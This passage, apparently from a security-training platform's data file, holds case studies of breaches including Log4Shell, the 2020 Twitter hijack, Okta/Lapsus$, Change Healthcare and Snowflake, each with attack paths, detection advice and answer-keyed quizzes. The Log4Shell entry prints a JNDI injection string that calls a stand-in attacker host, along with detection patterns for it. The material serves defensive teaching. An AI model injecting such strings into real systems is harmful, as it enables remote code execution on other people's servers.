      "Inventory and patch internet-exposed home-lab software (Plex had a known CVE chain) — attackers target the softest endpoint in an engineer's life.",
      "Hunt for infostealer families targeting your workforce; dark-web monitoring for your employees' credentials is table stakes.",
    ],
    trainLinks: [
      { label: "Crack weak hashes yourself — Binary Lab / hash drills", href: "/workbenches/binary" },
      { label: "Grep secrets from a breached host — Shell Range", href: "/workbenches/terminal" },
      { label: "Key-management lessons — Patch Runner", href: "/workbenches/patcher" },
    ],
    learnLinks: [
      { code: "FND-106", title: "Applied Cryptography for Operators", href: "/academy/fundamentals/FND-106" },
      { code: "FND-107", title: "Identity & Access Management Attacks", href: "/academy/fundamentals/FND-107" },
      { code: "DEF-503", title: "Digital Forensics", href: "/academy/defensive-ops/DEF-503" },
      { code: "PUR-502", title: "Telemetry, Logging & EDR Evasion", href: "/academy/purple-ops/PUR-502" },
    ],
    sources: [
      { label: "LastPass — Notice of Recent Security Incident (Dec 22, 2022)", url: "https://blog.lastpass.com/posts/notice-of-recent-security-incident" },
      { label: "LastPass — Security Incident Update & Recommended Actions (Mar 2023)", url: "https://blog.lastpass.com/posts/security-incident-update-recommended-actions" },
    ],
    tags: ["infostealer", "session cookie", "MFA bypass", "Plex", "AWS S3", "key vault", "zero-knowledge"],
    quiz: {
      question: "The attacker bypassed MFA without ever defeating it technically. How?",
      options: [
        "They reverse-engineered LastPass's TOTP algorithm",
        "They intercepted SMS one-time codes with a fake cell tower",
        "Infostealer malware captured live session cookies from the engineer's browser — an already-authenticated session needs no second factor",
        "They called the help desk and reset the engineer's MFA device",
      ],
      answer: 2,
      explain:
        "MFA protects authentication, not sessions. Once the browser holds a valid session cookie, whoever holds the cookie IS the user. This is why session-token theft (and its enterprise cousin, AiTM phishing) is the dominant modern MFA bypass — and why mitigations are number-matching, token binding and hardware keys rather than 'stronger' one-time codes.",
    },
  },

  // ─────────────────────────────── 7. Log4Shell ───────────────────────────────
  {
    slug: "log4shell-2021",
    title: "Log4Shell — The Bug That Was Everywhere",
    company: "Apache Log4j ecosystem (thousands of vendors & orgs)",
    year: 2021,
    sector: "Open-source ecosystem / everything",
    actor: "Many: from script kiddies to state actors (e.g., Iranian APT actors observed within days)",
    motive: "Opportunistic RCE / mining / espionage",
    severity: "critical",
    summary:
      "In November 2021, Alibaba researcher Chen Zhaojun privately reported a remote-code-execution flaw in Apache Log4j 2, the ubiquitous Java logging library; it leaked publicly on December 9 and within hours attackers were spraying the internet. Any application that logged attacker-controlled strings — User-Agent headers, chat messages, form fields — could be tricked into fetching and executing remote Java code via a JNDI lookup: ${jndi:ldap://attacker.example/a}. Cloudflare and Akamai logged millions of exploit attempts within days; everyone from Apple iCloud to Minecraft servers and VMware appliances were exposed.",
    entryVector: "JNDI lookup string (${jndi:ldap://...}) in any data that a vulnerable Log4j version logs — RCE via a single string.",
    timeline: [
      { date: "Nov 24, 2021", event: "Chen Zhaojun reports the flaw privately to Apache (later assigned CVE-2021-44228)." },
      { date: "Dec 9-10, 2021", event: "Exploit details leak publicly; mass scanning begins within hours — GitHub, game servers, and cloud front doors are hammered." },
      { date: "Dec 10, 2021", event: "Apache releases Log4j 2.15.0; CISA issues an emergency directive for federal agencies; vendors scramble to identify affected products." },
      { date: "Dec 10-14, 2021", event: "A bypass (CVE-2021-45046) forces 2.16.0; botnets, cryptominers and state actors (including Iranian APTs reported by Microsoft) pile in." },
      { date: "2022 onward", event: "Long tail: hundreds of products still unpatched; attackers keep finding exposed instances years later (Log4Shell remains on CISA's KEV catalog)." },
    ],
    attackPath: [
      { phase: "1 · Injection Point", tactic: "Initial Access", technique: "Exploit Public-Facing Application", attackId: "T1190", detail: "Any string an app logs — header, form field, chat message — triggers Log4j's JNDI lookup when wrapped like ${jndi:ldap://host/a}." },
      { phase: "2 · Remote Classload", tactic: "Execution", technique: "Java remote class loading via LDAP/RMI", attackId: "T1203", detail: "The lookup contacts the attacker's LDAP server, which returns a malicious Java object URL; the JVM loads and runs it (subject to local protections)." },
      { phase: "3 · Foothold", tactic: "Execution", technique: "Command & script interpreter", attackId: "T1059", detail: "First-stage stagers often ran simple shell commands to fingerprint the host and download a real payload." },
      { phase: "4 · Payload Variety", tactic: "varies", technique: "Cryptominers, botnets, web shells, implants", attackId: "T1496 / T1505.003", detail: "Because the bug was everywhere, payload diversity was extreme: Monero miners and Mirai botnets on the low end, hands-on-keyboard intrusions at nation-state victims on the high end." },
      { phase: "5 · Lateral / Persistence", tactic: "Lateral Movement", technique: "Exploitation of internal Log4j surfaces", attackId: "T1210", detail: "Interior applications and appliances (printers, VM platforms, security tools) ran vulnerable Log4j too — the same string worked twice." },
    ],
    impact:
      "Rated 10.0 CVSS; CISA director called it one of the most serious vulnerabilities she'd seen. Millions of exploit attempts within 72 hours of disclosure; Belgian Defense Ministry, Iran's state services and many private firms suffered real intrusions. The event created the SBOM movement's urgency: organizations literally could not list where Log4j lived in their estate.",
    detection: [
      "Outbound LDAP/RMI (ports 389/1099 etc.) from JVM application servers is the loudest indicator — block and alert on it at the egress.",
      "Scan for the literal patterns (${jndi:, ${lower:j) in ingress traffic and logs — including obfuscation variants.",
      "SBOMs and dependency inventories turn 'where do we even run Log4j?' from a two-week crisis into a five-minute query.",
      "Egress filtering (JVMs rarely need outbound LDAP) plus runtime protection (lookups disabled: log4j2.formatMsgNoLookups=true) buys patch time.",
      "Watch for delayed second-wave exploitation — unpatched internal instances remain a live commodity on CISA's KEV for years.",
    ],
    trainLinks: [
      { label: "Inject it in a raw request — HTTP Repeater", href: "/workbenches/repeater" },
      { label: "Upgrade the vulnerable dependency — Patch Runner", href: "/workbenches/patcher" },
      { label: "Blast-radius scoring — CVSS Calculator", href: "/bounty/cvss" },
    ],
    learnLinks: [
      { code: "WEB-402", title: "Injection Attacks: SQLi & Command", href: "/academy/web-exploitation/WEB-402" },
      { code: "BIN-201", title: "Binary Fundamentals & Toolchain", href: "/academy/binary-and-re/BIN-201" },
      { code: "GOV-605", title: "Security Research & Secure Engineering", href: "/academy/security-leadership/GOV-605" },
      { code: "PUR-503", title: "Sigma, KQL & Hunting Queries", href: "/academy/purple-ops/PUR-503" },
    ],
    sources: [
      { label: "Apache — Log4j 2 security vulnerabilities (official advisory)", url: "https://logging.apache.org/log4j/2.x/security.html" },
    ],
    tags: ["Log4j", "JNDI", "RCE", "zero-day", "supply chain", "SBOM", "CVSS 10.0"],
    quiz: {
      question: "What made Log4Shell so uniquely dangerous compared to a typical web-app RCE?",
      options: [
        "It required no network access to exploit",
        "The vulnerable code was a logging library embedded in thousands of products — the same one-line string exploited countless apps and appliances, and most victims didn't know they ran Log4j",
        "It encrypted victims' files automatically",
        "It spread over SMB with no user interaction",
      ],
      answer: 1,
      explain:
        "Log4j wasn't a product, it was a dependency — silently embedded everywhere from Minecraft servers to security appliances. The exploitation itself was trivial (one string in anything that gets logged), but the real crisis was discovery: almost nobody had a software bill of materials. That's why Log4Shell is the canonical argument for SBOMs and dependency management, not just patching.",
    },
  },

  // ─────────────────────────────── 8. Twitter ───────────────────────────────
  {
    slug: "twitter-2020",
    title: "Twitter 2020 — 'I'm Calling From IT'",
    company: "Twitter",
    year: 2020,
    sector: "Social media",
    actor: "Young criminal crew (mastermind: 17-year-old Graham Ivan Clark, later sentenced)",
    motive: "Bitcoin scam profit",
    severity: "critical",
    summary:
      "On July 15, 2020, a small crew phoned work-from-home Twitter employees posing as the company's help desk dealing with VPN problems (a pretext made credible by real pandemic-era VPN issues). They extracted credentials from several employees, then leveraged what they learned about internal processes to target colleagues who had access to account-support tools. With those credentials they hijacked 130 accounts — Obama, Biden, Musk, Apple, Uber — and tweeted a bitcoin 'double your money' scam that harvested ~$118,000 in a few hours.",
    entryVector: "Phone spear-phishing (vishing) of WFH employees with a fake IT-helpdesk/VPN pretext.",
    timeline: [
      { date: "Jul 14-15, 2020", event: "Attackers phone Twitter employees posing as help desk; the 'VPN problem' pretext rings true in the pandemic WFH context; several employees give up credentials." },
      { date: "Jul 15, 2020 ~20:00 UTC", event: "Using knowledge of internal workflows, they pivot to employees with access to account-support ('admin') tools and take those over." },
      { date: "Jul 15, 2020 20:17 UTC+", event: "Tweets from Musk, Obama, Biden, Gates, Apple, Uber and others promote a bitcoin-doubling scam; ~$118k flows to scam wallets." },
      { date: "Jul 15, 2020 21:45 UTC", event: "Twitter acknowledges the incident, locks compromised accounts and blocks verified users from tweeting during response." },
      { date: "Jul 30-31, 2020", event: "DOJ charges three individuals; Florida prosecutes the 17-year-old mastermind (3 years prison). Twitter: 130 targeted, 45 tweeted, 36 DMs accessed, 7 data-exported." },
    ],
    attackPath: [
      { phase: "1 · Pretext", tactic: "Reconnaissance", technique: "Social engineering recon of WFH context", attackId: "T1591 / T1592", detail: "The crew exploited the moment: everyone had VPN problems in July 2020, so 'IT calling about your VPN' was expected, not suspicious." },
      { phase: "2 · Initial Access", tactic: "Initial Access", technique: "Spearphishing Voice (vishing)", attackId: "T1566.004", detail: "Calls harvested credentials from employees — some without admin rights." },
      { phase: "3 · Internal Learning", tactic: "Discovery", technique: "Process & tool discovery via insider access", attackId: "T1087 / T1082", detail: "Inside internal systems, the crew learned who REALLY held the powerful tools, then re-targeted those colleagues specifically." },
      { phase: "4 · Privileged Access", tactic: "Privilege Escalation", technique: "Valid Accounts — support tool operators", attackId: "T1078", detail: "Credentials of support-tool operators turned into account takeover of any Twitter user, including world leaders." },
      { phase: "5 · Monetization", tactic: "Impact", technique: "Impersonation / financial fraud", attackId: "T1656", detail: "Coordinated bitcoin-scam tweets from 45 hijacked accounts — trust in verified handles weaponized for a smash-and-grab." },
    ],
    impact:
      "130 targeted accounts; 45 used to tweet the scam, 36 DM inboxes accessed, 7 full data exports. ~$118k in bitcoin stolen — pocket change, but the reputational damage was enormous: the account-recovery tools of the world's loudest communications platform fell to phone calls. FTC settlement and $809k NY fines followed; the mastermind got 3 years.",
    detection: [
      "Vishing-resistant process design: help-desk and tool access must require more than spoken words — callback verification, in-app approvals.",
      "Least privilege on internal admin tools: 'account support' roles should never include email-change + tweet-from-account + data-export in one bundle.",
      "Alert on admin-tool use that changes credentials/emails for high-value accounts, and require two-person integrity for VIP targets.",
      "Monitor impossible admin sessions: simultaneous tool logins, unusual geographies, odd hours — the crew used the tools live for hours.",
      "Train for the 'IT calls YOU' scenario — inbound-call verification procedures are as basic as they are neglected.",
    ],
    trainLinks: [
      { label: "Build the help-desk pretext — Social Engineering Lab", href: "/workbenches/soceng" },
      { label: "Score the psychological levers — SocEng Lab", href: "/workbenches/soceng" },
      { label: "Drill the vishing kill chain — GAUNTLET", href: "/gauntlet" },
    ],
    learnLinks: [
      { code: "SOC-101", title: "Social Engineering Psychology", href: "/academy/social-engineering/SOC-101" },
      { code: "SOC-103", title: "Vishing, Impersonation & Physical Pretexts", href: "/academy/social-engineering/SOC-103" },
      { code: "WEB-403", title: "Auth, Sessions & Access Control", href: "/academy/web-exploitation/WEB-403" },
      { code: "GOV-601", title: "Security Architecture & Zero Trust", href: "/academy/security-leadership/GOV-601" },
    ],
    sources: [
      { label: "Twitter/X — An update on our security incident (official post-mortem)", url: "https://blog.x.com/en/company/an-update-on-our-security-incident" },
      { label: "Wikipedia — 2020 Twitter account hijacking (full timeline)", url: "https://en.wikipedia.org/wiki/2020_Twitter_account_hijacking" },
    ],
    tags: ["vishing", "social engineering", "admin tools", "impersonation", "bitcoin scam", "WFH"],
    quiz: {
      question: "The Twitter attackers initially reached employees WITHOUT admin-tool permissions. How did that still lead to full account takeovers?",
      options: [
        "They brute-forced the admin tools' passwords",
        "They used the first employees' access to learn internal processes and identify which colleagues held the powerful tools, then vished those specific people",
        "They exploited an unpatched VPN to bypass permissions",
        "They bribed an insider with admin access",
      ],
      answer: 1,
      explain:
        "This 'land and expand' social engineering is the professional pattern: any internal access becomes reconnaissance about who really holds power, enabling precise re-targeting. Defenses must assume attackers can learn your org chart and tooling from the inside: privilege must be least-privilege, and high-power actions need independent verification, not just credentials of whoever the attacker happens to reach next.",
    },
  },

  // ─────────────────────────────── 9. Okta / Lapsus$ ───────────────────────────────
  {
    slug: "okta-2022",
    title: "Okta — The Subcontractor's Laptop",
    company: "Okta (via subcontractor Sitel)",
    year: 2022,
    sector: "Identity & SSO",
    actor: "Lapsus$",
    motive: "Access / extortion leverage",
    severity: "high",
    summary:
      "In January 2022, Lapsus$ compromised the machine of an engineer working for Sitel — a third-party customer-support subcontractor for Okta. From that workstation they used remote desktop access into Okta's support console with the engineer's own privileged session. For 25 continuous minutes on January 20-21 they browsed the admin interface (screenshots later leaked on March 22), with potential visibility into session tokens of a small percentage (2.5%, ~366) of Okta's customer tenants. Okta's own detection caught a suspicious new-factor enrollment on the account — but because the activity flowed through a trusted sub-processor, full understanding took two months.",
    entryVector: "Compromised subcontractor engineer's workstation → RDP into Okta support console using the engineer's privileged remote-support session.",
    timeline: [
      { date: "Jan 20, 2022 23:18 UTC", event: "Okta security gets an alert: a new factor added to a Sitel employee's Okta account from a new location — the first signal." },
      { date: "Jan 20-21, 2022", event: "Lapsus$ holds RDP access through the subcontractor's remote-support connection for ~25 minutes, viewing the support admin console." },
      { date: "Jan-Mar 2022", event: "Okta engages Sitel to investigate; Sitel's first-party investigation stalls — the subcontractor relationship blindsides response." },
      { date: "Mar 22, 2022", event: "Lapsus$ publishes screenshots of the Okta admin panel; Okta discloses the January compromise publicly the same day." },
      { date: "Mar 25, 2022 & Apr 2022", event: "Okta's investigation concludes: 25 minutes of control, ~2.5% of customers (366 tenants) potentially in view via session-token access; Okta overhauls third-party access policies." },
    ],
    attackPath: [
      { phase: "1 · Vendor Compromise", tactic: "Initial Access", technique: "Compromise trusted third party", attackId: "T1199", detail: "Lapsus$ didn't attack Okta — they attacked Sitel, a support subcontractor with privileged access into Okta systems (the SolarWinds lesson, service-desk edition)." },
      { phase: "2 · Workstation Access", tactic: "Initial Access", technique: "Compromised engineer endpoint (infostealer/credential theft)", attackId: "T1555 / T1539", detail: "The engineer's machine was compromised; Lapsus$ reportedly obtained credentials for the remote-support workflow." },
      { phase: "3 · Privileged Session Hijack", tactic: "Privilege Escalation", technique: "Remote Desktop + valid support session", attackId: "T1078 / T1021.001", detail: "Using the engineer's remote desktop bridge, they entered the Okta support console with the engineer's live privileges — 25 minutes of admin-console browsing." },
      { phase: "4 · Recon", tactic: "Discovery", technique: "Enumerate tenants / find spreadsheets", attackId: "T1087 / T1213", detail: "Screenshots showed user lists; reporting indicated spreadsheets of accounts were seen during access." },
      { phase: "5 · Public Leverage", tactic: "Impact", technique: "Reputation damage via leak", attackId: "T1657 / n/a", detail: "Two months later, Lapsus$ weaponized screenshots for maximum trust damage — for an identity company, perception IS the attack surface." },
    ],
    impact:
      "~2.5% of customers (366 tenants) potentially affected via visible session tokens; unknown downstream impact as customers reset sessions. Okta's brand — 'the identity company' — took the deepest wound: the SEC-8K era's clearest case of sub-processor trust failing. Okta subsequently curtailed third-party remote access and accelerated its own transparency reporting.",
    detection: [
      "Third-party access is YOUR attack surface: subcontractor privileged sessions need the same MFA/device posture, session recording, and just-in-time scoping as employees.",
      "New-MFA-factor enrollment alerts fired on day one — but nobody correlated the sub-processor context; detection must map alerts to the vendor relationship.",
      "Session recording on privileged support consoles (typical in PAM/BeyondTrust-style setups) turns a 25-minute mystery into a replayable evidence file.",
      "Contractual response obligations for subprocessors (SLAs, cooperation, logs) determine whether you learn in 2 days or 2 months.",
      "Hunt for RDP usage into support tooling from new source machines — the session was valid, the endpoint was not.",
    ],
    trainLinks: [
      { label: "The vendor-trust attack chain — OPSEC Simulator", href: "/workbenches/opsec" },
      { label: "Write the new-factor alert — Purple Studio", href: "/workbenches/purple" },
      { label: "IAM tradecraft drills — GAUNTLET", href: "/gauntlet" },
    ],
    learnLinks: [
      { code: "FND-107", title: "Identity & Access Management Attacks", href: "/academy/fundamentals/FND-107" },
      { code: "GOV-603", title: "GRC: Governance, Audit & Compliance", href: "/academy/security-leadership/GOV-603" },
      { code: "WEB-403", title: "Auth, Sessions & Access Control", href: "/academy/web-exploitation/WEB-403" },
      { code: "DEF-501", title: "SOC Analyst: Alert Triage", href: "/academy/defensive-ops/DEF-501" },
    ],
    sources: [
      { label: "Okta — Investigation of the January 2022 Compromise", url: "https://www.okta.com/blog/company-and-culture/oktas-investigation-of-the-january-2022-compromise" },
      { label: "Okta — Concludes its Investigation (25 minutes, 2.5%)", url: "https://www.okta.com/blog/company-and-culture/okta-concludes-its-investigation-into-the-january-2022-compromise" },
      { label: "TechCrunch — Lapsus$ found spreadsheets of accounts", url: "https://techcrunch.com/2022/03/28/lapsus-passwords-okta-breach" },
    ],
    tags: ["Lapsus$", "third party", "subcontractor", "RDP", "session hijack", "identity provider"],
    quiz: {
      question: "What is the core architectural lesson of the Okta/Lapsus$ incident?",
      options: [
        "Okta's encryption was broken",
        "A vendor's privileged remote access is part of your identity attack surface — trust relationships extend your perimeter to your subcontractor's worst-secured laptop",
        "SSO products should not be used in enterprise environments",
        "Screenshots are a form of data exfiltration that must be blocked",
      ],
      answer: 1,
      explain:
        "Nothing in Okta's core product failed — the engineer's chain (subcontractor workstation → remote desktop → privileged support session) did. Okta authenticated the subcontractor correctly; the problem was how much standing, thinly-monitored privileged access that trust implied. Treat every sub-processor with privileged access as tier-0 attack surface: JIT access, session recording, hard device requirements.",
    },
  },

  // ─────────────────────────────── 10. Change Healthcare ───────────────────────────────
  {
    slug: "change-healthcare-2024",
    title: "Change Healthcare — Nine Days Inside the Pipes of US Healthcare",
    company: "Change Healthcare (UnitedHealth Group)",
    year: 2024,
    sector: "Healthcare / payments infrastructure",
    actor: "ALPHV/BlackCat (then RansomHub for double extortion)",
    motive: "Ransomware extortion",
    severity: "critical",
    summary:
      "In February 2024, ALPHV attackers logged into a Change Healthcare Citrix remote-access portal using stolen credentials — the account had no MFA. They roamed for nine days before detonating ransomware that took down the largest US healthcare claims clearinghouse: prescriptions stalled, pharmacies couldn't verify insurance, and providers went unpaid for weeks. Roughly 190 million individuals' data — the largest healthcare breach ever disclosed in the US — was exfiltrated. UnitedHealth's CEO told the Senate the company paid a $22M ransom; response costs passed $2B, and a second gang extorted the same stolen data.",
    entryVector: "Stolen credentials on a Citrix remote-access portal with no MFA (confirmed by CEO testimony).",
    timeline: [
      { date: "Feb 12, 2024", event: "ALPHV logs in using stolen credentials on a Citrix portal lacking MFA — beginning 9 days of quiet dwell and lateral movement." },
      { date: "Feb 21, 2024", event: "Ransomware detonates across Change Healthcare's estate; claims processing, pharmacy eligibility and provider payments halt nationwide." },
      { date: "Feb-Mar 2024", event: "Pharmacies and hospitals revert to paper; UnitedHealth advances billions in interest-free loans to keep providers solvent." },
      { date: "Mar 2024", event: "Dark-web posts indicate a ~$22M bitcoin payment by UnitedHealth to ALPHV (CEO Witty later confirms a ransom was paid in Senate testimony)." },
      { date: "Apr 2024", event: "ALPHV exit-scams its affiliates; a second gang (RansomHub) re-extorts with the same stolen data." },
      { date: "Oct 2024-Jan 2025", event: "Final tally: ~190 million individuals affected — the largest US healthcare data breach on record; response costs exceed $2.4B." },
    ],
    attackPath: [
      { phase: "1 · Credential Access", tactic: "Credential Access", technique: "Stolen credentials (infostealer market)", attackId: "T1555", detail: "Credentials for the remote-access portal were in criminal hands — purchased or harvested, the account worked." },
      { phase: "2 · Initial Access", tactic: "Initial Access", technique: "Valid Accounts — Citrix, no MFA", attackId: "T1078", detail: "The portal accepted username+password alone. Nine days of undetected access began with one successful login." },
      { phase: "3 · Dwell & Move", tactic: "Lateral Movement / Discovery", technique: "Internal recon and privilege growth", attackId: "T1021 / T1087", detail: "For 9 days the crew mapped the network and escalated — long enough to find both the crown-jewel data stores and the deployment paths for maximum impact." },
      { phase: "4 · Collection", tactic: "Collection", technique: "Bulk exfiltration of PII/PHI", attackId: "T1560 / T1567", detail: "Roughly 190M individuals' health and personal data staged and shipped out before encryption." },
      { phase: "5 · Impact", tactic: "Impact", technique: "Data Encrypted for Impact", attackId: "T1486", detail: "Ransomware froze the clearinghouse; US healthcare's payment plumbing stopped for weeks." },
      { phase: "6 · Re-Extortion", tactic: "Impact", technique: "Second extortion by new gang", attackId: "T1657", detail: "After the ALPHV payment and exit scam, RansomHub demanded more — proof that paying doesn't delete stolen data." },
    ],
    impact:
      "Largest US healthcare data breach: ~190M individuals. Weeks of nationwide claims/pharmacy disruption; UnitedHealth advanced >$9B in provider loans; response costs exceeded $2.4B; a $22M ransom paid — then a second gang extorted the same data. Systemic lesson: a single clearinghouse with no MFA was one login away from halting US healthcare cash flow.",
    detection: [
      "MFA on ALL remote access — no exceptions for 'internal' or legacy portals. Both Colonial (2021) and Change (2024) fell to password-only VPN/Citrix logins.",
      "Attackers dwelled 9 days: anomaly-based detection of lateral movement (new admin logons, unusual service access) is the kill switch between access and impact.",
      "Systemically-important third parties need regulator-grade scrutiny — healthcare ran on a single point of failure with invisible blast radius.",
      "Paying ransom doesn't undo exfiltration — assume data is resold; plan for re-extortion.",
      "Business-continuity mode (offline claims, contingency pharmacies) must be rehearsed, not improvised.",
    ],
    trainLinks: [
      { label: "Hunt the 9-day dwell — Purple Studio", href: "/workbenches/purple" },
      { label: "Post-breach OPSEC trade-offs — OPSEC Simulator", href: "/workbenches/opsec" },
      { label: "Risk-score single points of failure — GOV courses", href: "/academy/security-leadership" },
    ],
    learnLinks: [
      { code: "GOV-602", title: "Threat Modeling & Risk Management", href: "/academy/security-leadership/GOV-602" },
      { code: "DEF-501", title: "SOC Analyst: Alert Triage", href: "/academy/defensive-ops/DEF-501" },
      { code: "FND-107", title: "Identity & Access Management Attacks", href: "/academy/fundamentals/FND-107" },
      { code: "GOV-603", title: "GRC: Governance, Audit & Compliance", href: "/academy/security-leadership/GOV-603" },
    ],
    sources: [
      { label: "HIPAA Journal — Change Healthcare attack timeline & testimony", url: "https://www.hipaajournal.com/change-healthcare-responding-to-cyberattack" },
      { label: "Healthcare Dive — 190 million individuals affected", url: "https://www.healthcaredive.com/news/change-healthcare-cyberattack-affects-190-million-unitedhealth/738351" },
      { label: "US House Energy & Commerce — What We Learned (CEO testimony)", url: "https://energycommerce.house.gov/posts/what-we-learned-change-healthcare-cyber-attack" },
    ],
    tags: ["ransomware", "no MFA", "Citrix", "healthcare", "190M records", "double extortion", "critical infrastructure"],
    quiz: {
      question: "CEO Andrew Witty's Senate testimony confirmed the initial access vector. What was it?",
      options: [
        "A zero-day RCE in the claims-processing application",
        "A compromised Citrix remote-access portal lacking multi-factor authentication, entered with stolen credentials",
        "A phishing email that led an admin to run malware",
        "An insider selling database access",
      ],
      answer: 1,
      explain:
        "Not exotic: a stolen password on a portal without MFA. The same vector as Colonial Pipeline 2021. When you assess a company's vulnerability, the question 'which remote-access entry points lack MFA' belongs in the first hour — it is the highest-probability path to catastrophic compromise in modern intrusions, as this platform's VAPT Simulator drills.",
    },
  },

  // ─────────────────────────────── 11. Snowflake customer campaign ───────────────────────────────
  {
    slug: "snowflake-2024",
    title: "Snowflake — Steal Now, Decrypt Never",
    company: "Snowflake customers (Ticketmaster, Santander, Advance Auto Parts & ~165 orgs)",
    year: 2024,
    sector: "Cloud data platforms",
    actor: "UNC5537 (linked to ShinyHunters)",
    motive: "Data theft & extortion",
    severity: "critical",
    summary:
      "In April-June 2024, attackers logged into dozens of Snowflake customer tenants using credentials harvested by infostealer malware — not by hacking Snowflake. The affected customer accounts lacked MFA. UNC5537 walked into enterprise data warehouses with valid usernames and passwords, bulk-exfiltrated data, and extorted victims: Ticketmaster (~560M records), Santander, and roughly 165 organizations in total. It was the textbook demonstration that in cloud, your users' infected laptops are your perimeter.",
    entryVector: "Infostealer-harvested customer credentials reused on Snowflake accounts without MFA.",
    timeline: [
      { date: "Pre-2024", event: "Infostealer malware on employees'/contractors' machines scoops Snowflake console credentials into criminal logs; many accounts lack MFA." },
      { date: "Apr 2024", event: "UNC5537 begins using the credentials at scale — bulk queries and exports from enterprise tenants (Mandiant later attributes the campaign)." },
      { date: "May-Jun 2024", event: "Extortion and leaks: ~560M Ticketmaster records offered on a criminal forum; Santander and dozens more confirmed; Advance Auto Parts data posted." },
      { date: "Jun 2024", event: "Mandiant publishes UNC5537 attribution; Snowflake states the platform wasn't breached, mandates MFA and publishes security hardening guidance." },
      { date: "2024 onward", event: "Final scope: ~165 customer organizations extorted or leaked; arrests follow (including a Canadian national); infostealer-log marketplaces boom." },
    ],
    attackPath: [
      { phase: "1 · Credential Harvest", tactic: "Credential Access", technique: "Infostealer logs", attackId: "T1555 / T1539", detail: "Endpoint malware captured Snowflake console usernames/passwords — often from contractors and personal machines." },
      { phase: "2 · Initial Access", tactic: "Initial Access", technique: "Valid Accounts — cloud console, no MFA", attackId: "T1078.004", detail: "Passwords alone opened enterprise data-warehouse consoles. No exploit, no malware in Snowflake itself, no vulnerability used." },
      { phase: "3 · Discovery", tactic: "Discovery", technique: "Database/schema enumeration", attackId: "T1213 / T1087", detail: "Standard queries mapped the warehouses: which databases, which tables, how much data per tenant." },
      { phase: "4 · Collection", tactic: "Collection", technique: "Bulk export via client tools", attackId: "T1560 / T1005", detail: "Data pulled with the same client software admins use (SnowSQL etc.), blending into normal usage patterns." },
      { phase: "5 · Extortion", tactic: "Exfiltration / Impact", technique: "Leak-site extortion", attackId: "T1567 / T1657", detail: "Victims named and samples posted; Ticketmaster's ~560M-record dataset offered for sale — some companies paid, some disclosed, some did both." },
    ],
    impact:
      "~165 organizations extorted; Ticketmaster's ~560M customer records and Santander's ~30M employee/customer records among the largest leaks of 2024. Zero platform vulnerabilities involved — pure credential abuse. The campaign forced an industry-wide reckoning with infostealer-driven 'password reuse at cloud scale' and pushed every major SaaS provider to hard-default MFA.",
    detection: [
      "MFA on every analytics/data console — treat BI and warehouse credentials as tier-1 secrets; the attacker used nothing but valid passwords.",
      "Hunt infostealer logs for YOUR domains (Snowflake account URLs): services like HIBP and commercial stealer-log feeds map your exposure before attackers use it.",
      "Anomalous query patterns — first-time client use, mass SELECT *, new source IPs/ASNs, unusually large result sets — are the detection frontier when credentials are valid.",
      "Egress and volume controls: alerts on atypical export sizes from warehouses catch bulk staging early.",
      "Contractor and personal-device access to data platforms is where credential hygiene dies: require managed devices or restrict by network + step-up auth.",
    ],
    trainLinks: [
      { label: "Cloud attack-surface drills — Shell Range", href: "/workbenches/terminal" },
      { label: "Spot the anomalous query — Purple Studio", href: "/workbenches/purple" },
      { label: "Credential exposure drills — GAUNTLET", href: "/gauntlet" },
    ],
    learnLinks: [
      { code: "CLD-401", title: "Cloud Attacks: AWS & Azure", href: "/academy/cloud-and-container/CLD-401" },
      { code: "FND-107", title: "Identity & Access Management Attacks", href: "/academy/fundamentals/FND-107" },
      { code: "NET-305", title: "OSINT Tradecraft", href: "/academy/network-and-ad/NET-305" },
      { code: "PUR-501", title: "Detection Engineering Fundamentals", href: "/academy/purple-ops/PUR-501" },
    ],
    sources: [
      { label: "Mandiant — UNC5537 Snowflake customer data theft campaign", url: "https://www.mandiant.com/resources/blog/unc5537-snowflake-data-theft-campaign" },
    ],
    tags: ["cloud", "infostealer", "no MFA", "data warehouse", "extortion", "UNC5537", "credential reuse"],
    quiz: {
      question: "Snowflake's platform itself was never breached in this campaign. What does that tell you about where 'hacking a company' actually happens in the cloud era?",
      options: [
        "The attackers used a secret Snowflare API that bypassed authentication",
        "An insider at Snowflake sold customer credentials",
        "Compromise moved to the identity layer: stolen endpoint credentials + accounts without MFA meant attackers simply logged in as customers — the platform was never the target",
        "Snowflake databases auto-exposed themselves due to a config bug",
      ],
      answer: 2,
      explain:
        "UNC5537's entire toolkit was: buy infostealer logs → try credentials → walk in. The lesson generalizes: most modern 'hacks' are credential attacks against the identity layer (Colonial: VPN password; Uber: bought creds + MFA fatigue; Change: Citrix password; LastPass: stolen session). Defense starts at MFA everywhere + hunting your own leaked credentials — which is exactly what you practice in this platform's VAPT and bounty labs.",
    },
  },

  // ─────────────────────────────── 12. Ivanti VPN ───────────────────────────────
  {
    slug: "ivanti-2024",
    title: "Ivanti VPN — Two Zero-Days Chained at the Edge",
    company: "Ivanti Connect Secure / Pulse Secure VPN customers (1000s of orgs)",
    year: 2024,
    sector: "Edge security appliances / all sectors",
    actor: "UNC5221 (plus dozens of follow-on groups after PoC release)",
    motive: "Espionage & access brokering",
    severity: "critical",
    summary:
      "In December 2023-January 2024, UNC5221 chained two Ivanti Connect Secure zero-days: an authentication bypass in the web component (CVE-2023-46805) and a server-side request forgery leading to RCE in the API (CVE-2024-21887). Together they gave unauthenticated remote-code-execution on the VPN appliances that guard enterprise perimeters. After Volexity's January 10 disclosure and proof-of-concept release, exploitation went global overnight — CISA issued Emergency Directive 24-01 ordering federal agencies to disconnect affected appliances, and Ivanti's own integrity checker initially missed compromised units.",
    entryVector: "Chained zero-days: CVE-2023-46805 (auth bypass) + CVE-2024-21887 (SSRF→RCE) on internet-facing Ivanti Connect Secure VPN appliances.",
    timeline: [
      { date: "Early Dec 2023", event: "Volexity detects suspicious lateral movement at a client; forensics trace back to the client's Ivanti VPN appliance — exploitation already in progress (zero-days, unknown)." },
      { date: "Jan 10, 2024", event: "Volexity discloses the two zero-days (CVE-2023-46805 + CVE-2024-21887) with IOCs; targeted exploitation by UNC5221 continues." },
      { date: "Jan 15, 2024", event: "Proof-of-concept chaining circulates; exploitation 'goes global' — opportunistic actors join, including ransomware precursor crews." },
      { date: "Jan 31, 2024", event: "CISA Emergency Directive ED 24-01: federal agencies must disconnect Ivanti Connect Secure appliances until integrity-checked and patched — a national-scale response." },
      { date: "2024 onward", event: "Ivanti ships patches, then more flaws surface (CVE-2024-21773, CVE-2024-21893); mass exploitation continues for months; thousands of appliances compromised globally." },
    ],
    attackPath: [
